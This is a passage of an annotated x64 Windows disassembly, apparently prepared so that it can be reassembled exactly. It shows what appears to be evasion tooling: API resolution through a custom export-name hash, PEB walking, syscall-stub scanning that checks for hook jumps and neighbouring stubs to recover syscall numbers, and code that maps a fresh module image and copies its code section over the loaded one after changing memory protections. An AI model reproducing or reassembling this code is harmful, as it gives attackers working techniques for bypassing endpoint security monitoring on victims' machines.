000016f0: 48 89 da                   mov rdx, rbx
000016f3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000016f8: 48 83 c0 01                add rax, 1
000016fc: 48 83 c2 01                add rdx, 1
00001700: 38 48 ff                   cmp byte ptr [rax - 1], cl
00001703: 75 d3                      jne 0x16d8
00001705: 0f b6 0a                   movzx ecx, byte ptr [rdx]
00001708: 84 c9                      test cl, cl
0000170a: 75 ec                      jne 0x16f8
0000170c: 41 b9 01 00 00 00          mov r9d, 1
00001712: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00001716: 44 89 c8                   mov eax, r9d
00001719: 5b                         pop rbx
0000171a: 5e                         pop rsi
0000171b: 5f                         pop rdi
0000171c: 5d                         pop rbp
0000171d: c3                         ret
0000171e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001720: 44 0f b6 43 01             movzx r8d, byte ptr [rbx + 1]
00001725: 48 83 c3 01                add rbx, 1
00001729: 45 84 c0                   test r8b, r8b
0000172c: 74 3a                      je 0x1768
0000172e: 45 38 c2                   cmp r10b, r8b
00001731: 75 ed                      jne 0x1720
00001733: 48 89 d8                   mov rax, rbx
00001736: 44 89 d1                   mov ecx, r10d
00001739: 4c 89 da                   mov rdx, r11
0000173c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001740: 48 83 c0 01                add rax, 1
00001744: 48 83 c2 01                add rdx, 1
00001748: 38 48 ff                   cmp byte ptr [rax - 1], cl
0000174b: 75 d3                      jne 0x1720
0000174d: 0f b6 0a                   movzx ecx, byte ptr [rdx]
00001750: 84 c9                      test cl, cl
00001752: 75 ec                      jne 0x1740
00001754: eb b6                      jmp 0x170c
00001756: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001760: 44 29 c0                   sub eax, r8d
00001763: e9 43 ff ff ff             jmp 0x16ab
00001768: 48 8d 65 e8                lea rsp, [rbp - 0x18]
0000176c: 45 31 c9                   xor r9d, r9d
0000176f: 5b                         pop rbx
00001770: 44 89 c8                   mov eax, r9d
00001773: 5e                         pop rsi
00001774: 5f                         pop rdi
00001775: 5d                         pop rbp
00001776: c3                         ret
00001777: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001780: 45 31 c9                   xor r9d, r9d
00001783: 44 89 c8                   mov eax, r9d
00001786: c3                         ret
00001787: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001790: 44 0f b6 02                movzx r8d, byte ptr [rdx]
00001794: 31 f6                      xor esi, esi
00001796: 45 31 d2                   xor r10d, r10d
00001799: 49 89 e3                   mov r11, rsp
0000179c: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
000017a1: 45 84 c0                   test r8b, r8b
000017a4: 0f 85 39 fe ff ff          jne 0x15e3
000017aa: e9 bf fe ff ff             jmp 0x166e
000017af: 90                         nop
000017b0: 45 31 d2                   xor r10d, r10d
000017b3: 45 85 c9                   test r9d, r9d
000017b6: 0f 8f 49 fe ff ff          jg 0x1605
000017bc: 49 89 e3                   mov r11, rsp
000017bf: 90                         nop
000017c0: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
000017c5: e9 a4 fe ff ff             jmp 0x166e
000017ca: 90                         nop
000017cb: 90                         nop
000017cc: 90                         nop
000017cd: 90                         nop
000017ce: 90                         nop
000017cf: 90                         nop
000017d0: 8b 81 b4 00 00 00          mov eax, dword ptr [rcx + 0xb4]
000017d6: 85 c0                      test eax, eax
000017d8: 0f 84 82 00 00 00          je 0x1860
000017de: 53                         push rbx
000017df: 4c 8b 02                   mov r8, qword ptr [rdx]
000017e2: 48 89 d3                   mov rbx, rdx
000017e5: 44 8b 99 b0 00 00 00       mov r11d, dword ptr [rcx + 0xb0]
000017ec: 4d 01 c3                   add r11, r8
000017ef: 41 8b 43 04                mov eax, dword ptr [r11 + 4]
000017f3: 85 c0                      test eax, eax
000017f5: 74 61                      je 0x1858
000017f7: 4c 89 c2                   mov rdx, r8
000017fa: 48 2b 51 30                sub rdx, qword ptr [rcx + 0x30]
000017fe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001800: 41 89 c2                   mov r10d, eax
00001803: 45 8b 0b                   mov r9d, dword ptr [r11]
00001806: 49 8d 43 08                lea rax, [r11 + 8]
0000180a: 49 8d 4a f8                lea rcx, [r10 - 8]
0000180e: 4d 01 c1                   add r9, r8
00001811: 49 89 c8                   mov r8, rcx
00001814: 49 83 e0 fe                and r8, 0xfffffffffffffffe
00001818: 49 01 c0                   add r8, rax
0000181b: 48 d1 e9                   shr rcx, 1
0000181e: 74 22                      je 0x1842
00001820: 0f b6 48 01                movzx ecx, byte ptr [rax + 1]
00001824: 83 e1 f0                   and ecx, 0xfffffff0
00001827: 80 f9 a0                   cmp cl, 0xa0
0000182a: 75 0d                      jne 0x1839
0000182c: 0f b7 08                   movzx ecx, word ptr [rax]
0000182f: 81 e1 ff 0f 00 00          and ecx, 0xfff
00001835: 4a 01 14 09                add qword ptr [rcx + r9], rdx
00001839: 48 83 c0 02                add rax, 2
0000183d: 4c 39 c0                   cmp rax, r8
00001840: 75 de                      jne 0x1820
00001842: 4d 01 d3                   add r11, r10
00001845: 41 8b 43 04                mov eax, dword ptr [r11 + 4]
00001849: 85 c0                      test eax, eax
0000184b: 74 0b                      je 0x1858
0000184d: 4c 8b 03                   mov r8, qword ptr [rbx]
00001850: eb ae                      jmp 0x1800
00001852: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001858: 5b                         pop rbx
00001859: c3                         ret
0000185a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001860: c3                         ret
00001861: 90                         nop
00001862: 90                         nop
00001863: 90                         nop
00001864: 90                         nop
00001865: 90                         nop
00001866: 90                         nop
00001867: 90                         nop
00001868: 90                         nop
00001869: 90                         nop
0000186a: 90                         nop
0000186b: 90                         nop
0000186c: 90                         nop
0000186d: 90                         nop
0000186e: 90                         nop
0000186f: 90                         nop
00001870: 80 79 ff cc                cmp byte ptr [rcx - 1], 0xcc
00001874: 74 48                      je 0x18be
00001876: 45 85 c0                   test r8d, r8d
00001879: 74 1d                      je 0x1898
0000187b: 44 0f b6 41 03             movzx r8d, byte ptr [rcx + 3]
00001880: 44 0f b6 09                movzx r9d, byte ptr [rcx]
00001884: 41 80 f8 e9                cmp r8b, 0xe9
00001888: 74 06                      je 0x1890
0000188a: 41 80 f9 e9                cmp r9b, 0xe9
0000188e: 75 38                      jne 0x18c8
00001890: 83 c2 01                   add edx, 1
00001893: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001898: 48 89 c8                   mov rax, rcx
0000189b: 44 0f b6 41 e3             movzx r8d, byte ptr [rcx - 0x1d]
000018a0: 48 83 e9 20                sub rcx, 0x20
000018a4: 44 0f b6 48 e0             movzx r9d, byte ptr [rax - 0x20]
000018a9: 41 80 f8 e9                cmp r8b, 0xe9
000018ad: 74 06                      je 0x18b5
000018af: 41 80 f9 e9                cmp r9b, 0xe9
000018b3: 75 13                      jne 0x18c8
000018b5: 83 c2 01                   add edx, 1
000018b8: 80 78 df cc                cmp byte ptr [rax - 0x21], 0xcc
000018bc: 75 da                      jne 0x1898
000018be: 31 c0                      xor eax, eax
000018c0: c3                         ret
000018c1: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000018c8: 31 c0                      xor eax, eax
000018ca: 41 80 f9 4c                cmp r9b, 0x4c
000018ce: 74 08                      je 0x18d8
000018d0: c3                         ret
000018d1: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000018d8: 80 79 01 8b                cmp byte ptr [rcx + 1], 0x8b
000018dc: 75 f2                      jne 0x18d0
000018de: 80 79 02 d1                cmp byte ptr [rcx + 2], 0xd1
000018e2: 75 da                      jne 0x18be
000018e4: 41 80 f8 b8                cmp r8b, 0xb8
000018e8: 75 d4                      jne 0x18be
000018ea: 80 79 06 00                cmp byte ptr [rcx + 6], 0
000018ee: 75 e0                      jne 0x18d0
000018f0: 0f b6 41 05                movzx eax, byte ptr [rcx + 5]
000018f4: c1 e0 08                   shl eax, 8
000018f7: 41 89 c0                   mov r8d, eax
000018fa: 0f b6 41 04                movzx eax, byte ptr [rcx + 4]
000018fe: 44 09 c0                   or eax, r8d
00001901: 01 d0                      add eax, edx
00001903: c3                         ret
00001904: 90                         nop
00001905: 90                         nop
00001906: 90                         nop
00001907: 90                         nop
00001908: 90                         nop
00001909: 90                         nop
0000190a: 90                         nop
0000190b: 90                         nop
0000190c: 90                         nop
0000190d: 90                         nop
0000190e: 90                         nop
0000190f: 90                         nop
00001910: 48 b8 5c 00 3f 00 3f 00 5c 00 movabs rax, 0x5c003f003f005c   ; UTF-16LE literal "\??\"
0000191a: 55                         push rbp
0000191b: 48 89 e5                   mov rbp, rsp
0000191e: 41 57                      push r15
00001920: 41 56                      push r14
00001922: 41 55                      push r13
00001924: 4d 89 c5                   mov r13, r8
00001927: 41 54                      push r12
00001929: 57                         push rdi
0000192a: 48 89 d7                   mov rdi, rdx
0000192d: 56                         push rsi
0000192e: 48 89 ce                   mov rsi, rcx
00001931: 4c 89 c1                   mov rcx, r8
00001934: 53                         push rbx
00001935: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00001939: 48 81 ec 20 01 00 00       sub rsp, 0x120
00001940: 48 89 84 24 b6 00 00 00    mov qword ptr [rsp + 0xb6], rax
00001948: 31 c0                      xor eax, eax
0000194a: 66 89 84 24 be 00 00 00    mov word ptr [rsp + 0xbe], ax
00001952: e8 59 17 00 00             call 0x30b0
00001957: 31 c9                      xor ecx, ecx
00001959: 8d 54 00 0a                lea edx, [rax + rax + 0xa]
0000195d: 49 89 c4                   mov r12, rax
00001960: e8 eb 03 00 00             call 0x1d50
00001965: 45 89 e4                   mov r12d, r12d
00001968: 48 8d 94 24 b6 00 00 00    lea rdx, [rsp + 0xb6]
00001970: 41 b8 08 00 00 00          mov r8d, 8
00001976: 48 89 c3                   mov rbx, rax
00001979: 48 89 c1                   mov rcx, rax
0000197c: e8 1f 16 00 00             call 0x2fa0
00001981: 4f 8d 04 24                lea r8, [r12 + r12]
00001985: 4c 89 ea                   mov rdx, r13
00001988: 48 8d 4b 08                lea rcx, [rbx + 8]
0000198c: e8 0f 16 00 00             call 0x2fa0
00001991: 48 89 d9                   mov rcx, rbx
00001994: 48 89 9c 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rbx
0000199c: 48 c7 84 24 c0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc0], 0
000019a8: e8 03 17 00 00             call 0x30b0
000019ad: c7 44 24 30 60 00 00 00    mov dword ptr [rsp + 0x30], 0x60
000019b5: 48 89 f1                   mov rcx, rsi
000019b8: 48 8d 94 24 80 00 00 00    lea rdx, [rsp + 0x80]
000019c0: 01 c0                      add eax, eax
000019c2: c7 44 24 28 01 00 00 00    mov dword ptr [rsp + 0x28], 1
000019ca: 4c 8d 8c 24 f0 00 00 00    lea r9, [rsp + 0xf0]
000019d2: 41 b8 89 00 12 00          mov r8d, 0x120089
000019d8: 66 89 84 24 c0 00 00 00    mov word ptr [rsp + 0xc0], ax
000019e0: 83 c0 02                   add eax, 2
000019e3: 66 89 84 24 c2 00 00 00    mov word ptr [rsp + 0xc2], ax
000019eb: 48 8d 84 24 c0 00 00 00    lea rax, [rsp + 0xc0]
000019f3: 48 89 84 24 00 01 00 00    mov qword ptr [rsp + 0x100], rax
000019fb: 48 8d 84 24 d0 00 00 00    lea rax, [rsp + 0xd0]
00001a03: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00001a08: 48 c7 84 24 d0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd0], 0
00001a14: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00001a20: c7 84 24 f0 00 00 00 30 00 00 00 mov dword ptr [rsp + 0xf0], 0x30
00001a2b: 48 c7 84 24 f8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xf8], 0
00001a37: c7 84 24 08 01 00 00 40 00 00 00 mov dword ptr [rsp + 0x108], 0x40
00001a42: 48 c7 84 24 10 01 00 00 00 00 00 00 mov qword ptr [rsp + 0x110], 0
00001a4e: 48 c7 84 24 18 01 00 00 00 00 00 00 mov qword ptr [rsp + 0x118], 0
00001a5a: 48 c7 84 24 80 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x80], 0
00001a66: e8 a5 1e 00 00             call 0x3910
00001a6b: 85 c0                      test eax, eax
00001a6d: 74 11                      je 0x1a80
00001a6f: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00001a73: 5b                         pop rbx
00001a74: 5e                         pop rsi
00001a75: 5f                         pop rdi
00001a76: 41 5c                      pop r12
00001a78: 41 5d                      pop r13
00001a7a: 41 5e                      pop r14
00001a7c: 41 5f                      pop r15
00001a7e: 5d                         pop rbp
00001a7f: c3                         ret
00001a80: 4c 63 6f 3c                movsxd r13, dword ptr [rdi + 0x3c]
00001a84: 31 c9                      xor ecx, ecx
00001a86: 48 c7 84 24 e0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe0], 0
00001a92: 48 c7 84 24 e8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe8], 0
00001a9e: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
00001aaa: 49 01 fd                   add r13, rdi
00001aad: 45 8b 75 50                mov r14d, dword ptr [r13 + 0x50]
00001ab1: 44 89 f2                   mov edx, r14d
00001ab4: e8 97 02 00 00             call 0x1d50
00001ab9: 44 89 74 24 38             mov dword ptr [rsp + 0x38], r14d
00001abe: 45 31 c9                   xor r9d, r9d
00001ac1: 45 31 c0                   xor r8d, r8d
00001ac4: 49 89 c4                   mov r12, rax
00001ac7: 48 8d 84 24 88 00 00 00    lea rax, [rsp + 0x88]
00001acf: 48 89 f1                   mov rcx, rsi
00001ad2: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
00001adb: 48 89 44 24 40             mov qword ptr [rsp + 0x40], rax
00001ae0: 48 8d 84 24 e0 00 00 00    lea rax, [rsp + 0xe0]
00001ae8: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
00001af0: 4c 89 64 24 30             mov qword ptr [rsp + 0x30], r12
00001af5: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00001afa: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001b03: e8 48 21 00 00             call 0x3c50
00001b08: 85 c0                      test eax, eax
00001b0a: 0f 85 5f ff ff ff          jne 0x1a6f
00001b10: 41 0f b7 45 14             movzx eax, word ptr [r13 + 0x14]
00001b15: 4d 63 54 24 3c             movsxd r10, dword ptr [r12 + 0x3c]
00001b1a: 4c 8d b4 24 90 00 00 00    lea r14, [rsp + 0x90]
00001b22: 4c 8d 8c 24 98 00 00 00    lea r9, [rsp + 0x98]
00001b2a: 4d 89 f0                   mov r8, r14
00001b2d: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00001b35: 49 8d 54 05 18             lea rdx, [r13 + rax + 0x18]
00001b3a: 4f 8d 3c 22                lea r15, [r10 + r12]
00001b3e: 4c 89 4c 24 50             mov qword ptr [rsp + 0x50], r9
00001b43: 8b 42 0c                   mov eax, dword ptr [rdx + 0xc]
00001b46: 48 01 f8                   add rax, rdi
00001b49: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
00001b51: 8b 42 08                   mov eax, dword ptr [rdx + 8]
00001b54: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00001b5b: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
00001b63: 41 0f b7 47 14             movzx eax, word ptr [r15 + 0x14]
00001b68: 49 8d 44 07 18             lea rax, [r15 + rax + 0x18]
00001b6d: 8b 48 14                   mov ecx, dword ptr [rax + 0x14]
00001b70: 8b 40 10                   mov eax, dword ptr [rax + 0x10]
00001b73: c7 44 24 20 40 00 00 00    mov dword ptr [rsp + 0x20], 0x40
00001b7b: 89 44 24 5c                mov dword ptr [rsp + 0x5c], eax
00001b7f: 48 8d 44 24 7c             lea rax, [rsp + 0x7c]
00001b84: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00001b89: 89 4c 24 60                mov dword ptr [rsp + 0x60], ecx
00001b8d: 48 89 f1                   mov rcx, rsi
00001b90: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00001b95: e8 76 1e 00 00             call 0x3a10
00001b9a: 85 c0                      test eax, eax
00001b9c: 0f 85 cd fe ff ff          jne 0x1a6f
00001ba2: 8b 54 24 60                mov edx, dword ptr [rsp + 0x60]
00001ba6: 44 8b 44 24 5c             mov r8d, dword ptr [rsp + 0x5c]
00001bab: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00001bb3: 4c 01 e2                   add rdx, r12
00001bb6: e8 e5 13 00 00             call 0x2fa0
00001bbb: 48 8b 44 24 68             mov rax, qword ptr [rsp + 0x68]
00001bc0: 4d 89 f0                   mov r8, r14
00001bc3: 48 89 f1                   mov rcx, rsi
00001bc6: 4c 8b 4c 24 50             mov r9, qword ptr [rsp + 0x50]
00001bcb: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00001bd2: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00001bd7: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
00001bdb: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00001bdf: e8 2c 1e 00 00             call 0x3a10
00001be4: 85 c0                      test eax, eax
00001be6: 0f 85 83 fe ff ff          jne 0x1a6f
00001bec: 41 8b 85 88 00 00 00       mov eax, dword ptr [r13 + 0x88]
00001bf3: 41 8b 8f 88 00 00 00       mov ecx, dword ptr [r15 + 0x88]
00001bfa: 4c 89 e2                   mov rdx, r12
00001bfd: 4c 8d 14 38                lea r10, [rax + rdi]
00001c01: 41 8b bd 8c 00 00 00       mov edi, dword ptr [r13 + 0x8c]
00001c08: 4c 8d ac 24 a0 00 00 00    lea r13, [rsp + 0xa0]
00001c10: 4c 89 94 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], r10
00001c18: 4c 89 54 24 60             mov qword ptr [rsp + 0x60], r10
00001c1d: 48 89 bc 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rdi
00001c25: e8 56 e7 ff ff             call 0x380
00001c2a: 4c 8b 7c 24 68             mov r15, qword ptr [rsp + 0x68]
00001c2f: 4d 89 e8                   mov r8, r13
00001c32: 48 89 f1                   mov rcx, rsi
00001c35: c7 44 24 20 04 00 00 00    mov dword ptr [rsp + 0x20], 4
00001c3d: 4c 8d 8c 24 a8 00 00 00    lea r9, [rsp + 0xa8]
00001c45: 41 89 c6                   mov r14d, eax
00001c48: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00001c4f: 4c 89 7c 24 28             mov qword ptr [rsp + 0x28], r15
00001c54: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00001c5c: 4c 89 4c 24 68             mov qword ptr [rsp + 0x68], r9
00001c61: e8 aa 1d 00 00             call 0x3a10
00001c66: 85 c0                      test eax, eax
00001c68: 0f 85 01 fe ff ff          jne 0x1a6f
00001c6e: 4c 8b 54 24 60             mov r10, qword ptr [rsp + 0x60]
00001c73: 44 89 f2                   mov edx, r14d
00001c76: 49 89 f8                   mov r8, rdi
00001c79: 4c 01 e2                   add rdx, r12
00001c7c: 4c 89 d1                   mov rcx, r10
00001c7f: e8 1c 13 00 00             call 0x2fa0
00001c84: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
00001c88: 4d 89 e8                   mov r8, r13
00001c8b: 48 89 f1                   mov rcx, rsi
00001c8e: 4c 89 7c 24 28             mov qword ptr [rsp + 0x28], r15
00001c93: 4c 8b 4c 24 68             mov r9, qword ptr [rsp + 0x68]
00001c98: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00001c9f: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00001ca3: e8 68 1d 00 00             call 0x3a10
00001ca8: 85 c0                      test eax, eax
00001caa: 0f 85 bf fd ff ff          jne 0x1a6f
00001cb0: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001cb9: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001cbd: 4d 89 e0                   mov r8, r12
00001cc0: 31 d2                      xor edx, edx
00001cc2: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001cc6: ff 96 c8 00 00 00          call qword ptr [rsi + 0xc8]
00001ccc: 49 89 d8                   mov r8, rbx
00001ccf: 31 d2                      xor edx, edx
00001cd1: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001cda: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001cde: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001ce2: ff 96 c8 00 00 00          call qword ptr [rsi + 0xc8]
00001ce8: e9 82 fd ff ff             jmp 0x1a6f
00001ced: 90                         nop
00001cee: 90                         nop
00001cef: 90                         nop
; --- custom 32-bit API-name hash (case-sensitive export name) ---
00001cf0: 0f b6 01                   movzx eax, byte ptr [rcx]
00001cf3: 84 c0                      test al, al
00001cf5: 74 49                      je 0x1d40
00001cf7: 41 b8 10 00 00 00          mov r8d, 0x10
00001cfd: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001d00: 0f be d0                   movsx edx, al
00001d03: 48 83 c1 01                add rcx, 1
00001d07: 42 8d 04 02                lea eax, [rdx + r8]
00001d0b: 89 c2                      mov edx, eax
00001d0d: c1 ea 08                   shr edx, 8
00001d10: 01 d0                      add eax, edx
00001d12: 41 89 c0                   mov r8d, eax
00001d15: 41 c1 e0 07                shl r8d, 7
00001d19: 41 31 c0                   xor r8d, eax
00001d1c: 0f b6 01                   movzx eax, byte ptr [rcx]
00001d1f: 84 c0                      test al, al
00001d21: 75 dd                      jne 0x1d00
00001d23: 44 89 c0                   mov eax, r8d
00001d26: 83 f0 09                   xor eax, 9
00001d29: 41 01 c0                   add r8d, eax
00001d2c: 44 89 c0                   mov eax, r8d
00001d2f: c1 e0 0d                   shl eax, 0xd
00001d32: 44 31 c0                   xor eax, r8d
00001d35: 41 89 c0                   mov r8d, eax
00001d38: 41 c1 e8 13                shr r8d, 0x13
00001d3c: 44 01 c0                   add eax, r8d
00001d3f: c3                         ret
00001d40: b8 29 20 05 00             mov eax, 0x52029
00001d45: c3                         ret
00001d46: 90                         nop
00001d47: 90                         nop
00001d48: 90                         nop
00001d49: 90                         nop
00001d4a: 90                         nop
00001d4b: 90                         nop
00001d4c: 90                         nop
00001d4d: 90                         nop
00001d4e: 90                         nop
00001d4f: 90                         nop
00001d50: 56                         push rsi
00001d51: 53                         push rbx
00001d52: 89 d3                      mov ebx, edx
00001d54: 48 83 ec 28                sub rsp, 0x28
00001d58: 85 db                      test ebx, ebx
00001d5a: 74 64                      je 0x1dc0
00001d5c: 48 89 ce                   mov rsi, rcx
00001d5f: e8 7c f5 ff ff             call 0x12e0
00001d64: 31 c9                      xor ecx, ecx
00001d66: ba 97 ed 11 d8             mov edx, 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
00001d6b: 49 89 c0                   mov r8, rax
00001d6e: e8 4d f2 ff ff             call 0xfc0
00001d73: 44 8d 43 01                lea r8d, [rbx + 1]
00001d77: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
00001d80: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
00001d84: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
00001d88: ba 08 00 00 00             mov edx, 8
00001d8d: ff d0                      call rax
00001d8f: 48 85 f6                   test rsi, rsi
00001d92: 74 1c                      je 0x1db0
00001d94: 48 85 c0                   test rax, rax
00001d97: 74 27                      je 0x1dc0
00001d99: 31 d2                      xor edx, edx
00001d9b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001da0: 0f b6 0c 16                movzx ecx, byte ptr [rsi + rdx]
00001da4: 88 0c 10                   mov byte ptr [rax + rdx], cl
00001da7: 48 83 c2 01                add rdx, 1
00001dab: 48 39 d3                   cmp rbx, rdx
00001dae: 75 f0                      jne 0x1da0
00001db0: 48 83 c4 28                add rsp, 0x28
00001db4: 5b                         pop rbx
00001db5: 5e                         pop rsi
00001db6: c3                         ret
00001db7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001dc0: 48 83 c4 28                add rsp, 0x28
00001dc4: 31 c0                      xor eax, eax
00001dc6: 5b                         pop rbx
00001dc7: 5e                         pop rsi
00001dc8: c3                         ret
00001dc9: 90                         nop
00001dca: 90                         nop
00001dcb: 90                         nop
00001dcc: 90                         nop
00001dcd: 90                         nop
00001dce: 90                         nop
00001dcf: 90                         nop
00001dd0: 48 83 ec 28                sub rsp, 0x28
00001dd4: 48 85 c9                   test rcx, rcx
00001dd7: 74 67                      je 0x1e40
00001dd9: e8 f2 12 00 00             call 0x30d0
00001dde: 01 c0                      add eax, eax
00001de0: 83 e8 01                   sub eax, 1
00001de3: 41 b8 10 00 00 00          mov r8d, 0x10
00001de9: 4c 8d 4c 01 01             lea r9, [rcx + rax + 1]
00001dee: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001df0: 0f b6 01                   movzx eax, byte ptr [rcx]
00001df3: 3c 60                      cmp al, 0x60
00001df5: 8d 50 e0                   lea edx, [rax - 0x20]
00001df8: 0f 47 c2                   cmova eax, edx
00001dfb: 48 83 c1 01                add rcx, 1
00001dff: 0f b6 d0                   movzx edx, al
00001e02: 42 8d 04 02                lea eax, [rdx + r8]
00001e06: 89 c2                      mov edx, eax
00001e08: c1 ea 08                   shr edx, 8
00001e0b: 01 d0                      add eax, edx
00001e0d: 41 89 c0                   mov r8d, eax
00001e10: 41 c1 e0 07                shl r8d, 7
00001e14: 41 31 c0                   xor r8d, eax
00001e17: 4c 39 c9                   cmp rcx, r9
00001e1a: 75 d4                      jne 0x1df0
00001e1c: 44 89 c0                   mov eax, r8d
00001e1f: 48 83 c4 28                add rsp, 0x28
00001e23: 83 f0 09                   xor eax, 9
00001e26: 44 01 c0                   add eax, r8d
00001e29: 41 89 c0                   mov r8d, eax
00001e2c: 41 c1 e0 0d                shl r8d, 0xd
00001e30: 44 31 c0                   xor eax, r8d
00001e33: 41 89 c0                   mov r8d, eax
00001e36: 41 c1 e8 13                shr r8d, 0x13
00001e3a: 44 01 c0                   add eax, r8d
00001e3d: c3                         ret
00001e3e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001e40: 31 c0                      xor eax, eax
00001e42: eb 9c                      jmp 0x1de0
00001e44: 90                         nop
00001e45: 90                         nop
00001e46: 90                         nop
00001e47: 90                         nop
00001e48: 90                         nop
00001e49: 90                         nop
00001e4a: 90                         nop
00001e4b: 90                         nop
00001e4c: 90                         nop
00001e4d: 90                         nop
00001e4e: 90                         nop
00001e4f: 90                         nop
00001e50: 41 55                      push r13
00001e52: b8 2b 00 00 00             mov eax, 0x2b
00001e57: 49 89 cd                   mov r13, rcx
00001e5a: 41 54                      push r12
00001e5c: 49 89 d4                   mov r12, rdx
00001e5f: 56                         push rsi
00001e60: 4c 89 e1                   mov rcx, r12
00001e63: 53                         push rbx
00001e64: 48 83 ec 38                sub rsp, 0x38
00001e68: 48 8d 54 24 2e             lea rdx, [rsp + 0x2e]
00001e6d: 66 89 44 24 2e             mov word ptr [rsp + 0x2e], ax
00001e72: e8 d9 11 00 00             call 0x3050
00001e77: 48 89 c3                   mov rbx, rax
00001e7a: 48 8d 48 03                lea rcx, [rax + 3]
00001e7e: e8 cd 10 00 00             call 0x2f50
00001e83: 44 29 e3                   sub ebx, r12d
00001e86: 41 c6 04 1c 00             mov byte ptr [r12 + rbx], 0
00001e8b: 4d 85 e4                   test r12, r12
00001e8e: 74 13                      je 0x1ea3
00001e90: 4c 89 e2                   mov rdx, r12
00001e93: 4c 89 e9                   mov rcx, r13
00001e96: 48 89 c6                   mov rsi, rax
00001e99: e8 52 ee ff ff             call 0xcf0
00001e9e: 48 85 c0                   test rax, rax
00001ea1: 75 0d                      jne 0x1eb0
00001ea3: 48 83 c4 38                add rsp, 0x38
00001ea7: 31 c0                      xor eax, eax
00001ea9: 5b                         pop rbx
00001eaa: 5e                         pop rsi
00001eab: 41 5c                      pop r12
00001ead: 41 5d                      pop r13
00001eaf: c3                         ret
00001eb0: 48 83 c4 38                add rsp, 0x38
00001eb4: 89 f6                      mov esi, esi
00001eb6: 5b                         pop rbx
00001eb7: 48 01 f0                   add rax, rsi
00001eba: 5e                         pop rsi
00001ebb: 41 5c                      pop r12
00001ebd: 41 5d                      pop r13
00001ebf: c3                         ret
00001ec0: 55                         push rbp
00001ec1: 48 89 e5                   mov rbp, rsp
00001ec4: 41 57                      push r15
00001ec6: 49 89 cf                   mov r15, rcx
00001ec9: 41 56                      push r14
00001ecb: 41 55                      push r13
00001ecd: 41 54                      push r12
00001ecf: 57                         push rdi
00001ed0: 56                         push rsi
00001ed1: 53                         push rbx
00001ed2: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00001ed6: 48 81 ec f0 00 00 00       sub rsp, 0xf0
